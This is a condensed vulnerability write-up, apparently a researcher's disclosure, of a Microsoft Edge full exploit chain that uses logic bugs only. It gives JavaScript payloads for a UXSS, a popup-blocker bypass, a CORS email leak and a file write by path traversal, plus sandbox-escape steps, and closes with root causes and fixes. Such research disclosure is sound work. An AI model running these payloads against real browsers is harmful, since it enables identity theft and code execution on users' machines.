---
title: "The Last Proof of Human Craft: Forging a Microsoft Edge Full Chain with Logic Bugs Only!"
date: 2026-12-28
source: "https://blog.orange.tw/posts/2026-10-the-last-proof-of-human-craft-browser-full-chain/"
vuln: browser-exploitation
tags: [edge, browser, uxss, cors, sandbox-escape, logic-bug]
---

# The Last Proof of Human Craft: Forging a Microsoft Edge Full Chain with Logic Bugs Only!

1. **Sourceless navigation UXSS:** Edge's `EdgeCAGuidanceNavigationThrottle` reacts to navigations from trusted Microsoft origins and reads `switch_profile` from the query string. When `Navigate()` is called without `source_contents`, Chromium binds the currently active tab; delay the trigger, switch tabs, and the browser-process navigation runs `javascript:` in the active tab's origin, even if that page sets CSP. A cross-window popup bypasses the trusted-origin check because the throttle checks the popup's `GetLastCommittedURL()`, not the opener:
```javascript
setTimeout(function(){ location.href = `https://guidance-ca-error/?email={email}&switch_profile={url}` }, 8000)
popup = window.open('https://login.live.com/', '_blank')
popup.location = `https://guidance-ca-error/?email={email}&switch_profile={url}`
```
2. **Popup-blocker bypass:** Edge's hardcoded popup whitelist grants `about:blank#quickAuthPopup`, after which the opener can navigate it; `popup = window.open('about:blank#quickAuthPopup', '_blank'); popup.location = 'https://malicious.tld';`.
3. **Signed-in profile + email leak:** OneAuth automatically signs Edge/WebView users into Microsoft sites, and a credentialed CORS misconfiguration on a browser-embedded property returns the signed-in profile's email:
```javascript
resp = await fetch('https://assets.msn.com/service/community/users/me?profile=social&it=edgeid', {method:'GET', mode:'cors', credentials:'include', referrerPolicy:'no-referrer', headers:{'Accept':'application/json'}}); body = await resp.json(); console.log(body.value[0].email)
```
4. **Privileged WebUI to arbitrary file write:** UXSS works on Immersive Reader (`read://`) because the custom scheme is missing from Chromium's JavaScript-URL blocklist. There, `chrome.edgeFeedbackPrivate.zipDiagnosticLogFiles` writes attacker JSON to a temp folder, follows `../` traversal, and a NUL byte removes the forced `.json` suffix:
```javascript
chrome.edgeFeedbackPrivate.zipDiagnosticLogFiles('LOL.ZIP', '{"logFiles":{"ORANGE":"AAAAAAAA"},"deviceInfo":{1337:1337}}')
```
5. **Sandbox escape:** overwrite `AppData\Local\Microsoft\Edge\User Data\AutoLaunchProtocolsComponent\1.0.0.10\protocols.json` to allow `telnet://` from any origin, navigate to `edge://restart`, drop a 32-bit `telnet.exe` in writable PATH directory `C:\Users\lowpriv\AppData\Local\Microsoft\WindowsApps`, and invoke the protocol handler; Windows searches PATH and runs the dropped binary.

Root cause: browser-initiated navigation lacks a bound source WebContents, privileged custom schemes are missing from the JavaScript-URL blocklist, and a diagnostic API writes attacker-named files into a user-writable profile directory.

Fix: bind browser-initiated navigation to the originating WebContents, validate `switch_profile` origins/schemes, block `javascript:` on all privileged schemes, sanitize diagnostic file paths and reject NUL bytes/traversal, protect auto-launch component configs, and keep user-writable directories out of PATH.